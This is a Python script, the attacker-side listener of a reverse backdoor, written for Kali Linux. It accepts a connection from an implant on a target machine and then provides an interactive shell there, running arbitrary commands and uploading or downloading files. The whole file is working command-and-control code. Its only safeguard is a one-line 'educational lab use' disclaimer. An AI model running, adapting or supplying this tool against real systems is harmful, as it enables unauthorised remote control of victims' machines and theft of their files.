#!/usr/bin/env python3
"""
Reverse Backdoor — Listener (Attacker Side)
============================================
Runs on the ATTACKER machine (your Kali Linux).
Listens for incoming connections from the backdoor,
then provides an interactive shell to control the target.

Features:
  - Interactive command prompt
  - Upload files TO the target
  - Download files FROM the target
  - Change directory on target
  - Exit cleanly

Usage (on attacker / Kali Linux):
    python listener.py
    python listener.py -p 4444

Requirements:
    Python 3 (standard library only)

⚠️  FOR EDUCATIONAL USE IN LAB ENVIRONMENTS ONLY
"""

import socket
import json
import base64
import os
import argparse


def get_arguments():
    parser = argparse.ArgumentParser(description="Backdoor Listener — C2 Server")
    parser.add_argument("-p", "--port", dest="port", type=int, default=4444,
                        help="Port to listen on (default: 4444)")
    return parser.parse_args()


def reliable_send(connection, data):
    """Serialize and send a command list."""
    json_data = json.dumps(data)
    connection.send(json_data.encode())


def reliable_receive(connection):
    """Receive and deserialize response data."""
    json_data = b""
    while True:
        try:
            json_data += connection.recv(65535)
            return json.loads(json_data)
        except ValueError:
            continue


def upload_file(connection, local_path):
    """Read local file, base64 encode, send to target."""
    filename = os.path.basename(local_path)
    with open(local_path, "rb") as f:
        encoded = base64.b64encode(f.read()).decode()
    reliable_send(connection, ["upload", filename, encoded])
    result = reliable_receive(connection)
    return result


def download_file(connection, remote_path):
    """Request file from target, decode and save locally."""
    reliable_send(connection, ["download", remote_path])
    encoded_content = reliable_receive(connection)
    filename = os.path.basename(remote_path)
    with open(filename, "wb") as f:
        f.write(base64.b64decode(encoded_content))
    return f"[+] File saved locally as: {filename}"


def run_backdoor(connection, address):
    """Interactive command loop after connection established."""
    print(f"\n[+] Connection established from: {address[0]}:{address[1]}")
    print("[*] Type 'help' for available commands\n")

    while True:
        try:
            command_input = input("backdoor~$ ").strip()

            if not command_input:
                continue

            # ── Special commands ──────────────────────
            if command_input == "help":
                print("""
  Commands:
    cd <path>              Change directory on target
    upload <local_file>    Upload file to target
    download <remote_file> Download file from target
    exit                   Close connection
    <any command>          Execute on target shell
                """)
                continue

            elif command_input.startswith("upload "):
                local_path = command_input[7:].strip()
                result = upload_file(connection, local_path)
                print(result)
                continue

            elif command_input.startswith("download "):
                remote_path = command_input[9:].strip()
                result = download_file(connection, remote_path)
                print(result)
                continue

            elif command_input == "exit":
                reliable_send(connection, ["exit"])
                connection.close()
                print("[*] Connection closed.")
                break

            # ── Regular shell command ─────────────────
            command_list = command_input.split()
            reliable_send(connection, command_list)

            result = reliable_receive(connection)
            if isinstance(result, bytes):
                print(result.decode(errors="ignore"))
            else:
                print(result)

        except KeyboardInterrupt:
            print("\n[!] Use 'exit' to close connection cleanly.")
        except Exception as e:
            print(f"[!] Error: {e}")
            break


def main():
    args = get_arguments()

    # Set up listening socket
    server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    server.bind(("0.0.0.0", args.port))
    server.listen(0)

    print(f"[*] Listening on port {args.port}...")
    print("[*] Waiting for incoming connection from backdoor...\n")

    connection, address = server.accept()
    run_backdoor(connection, address)


if __name__ == "__main__":
    main()
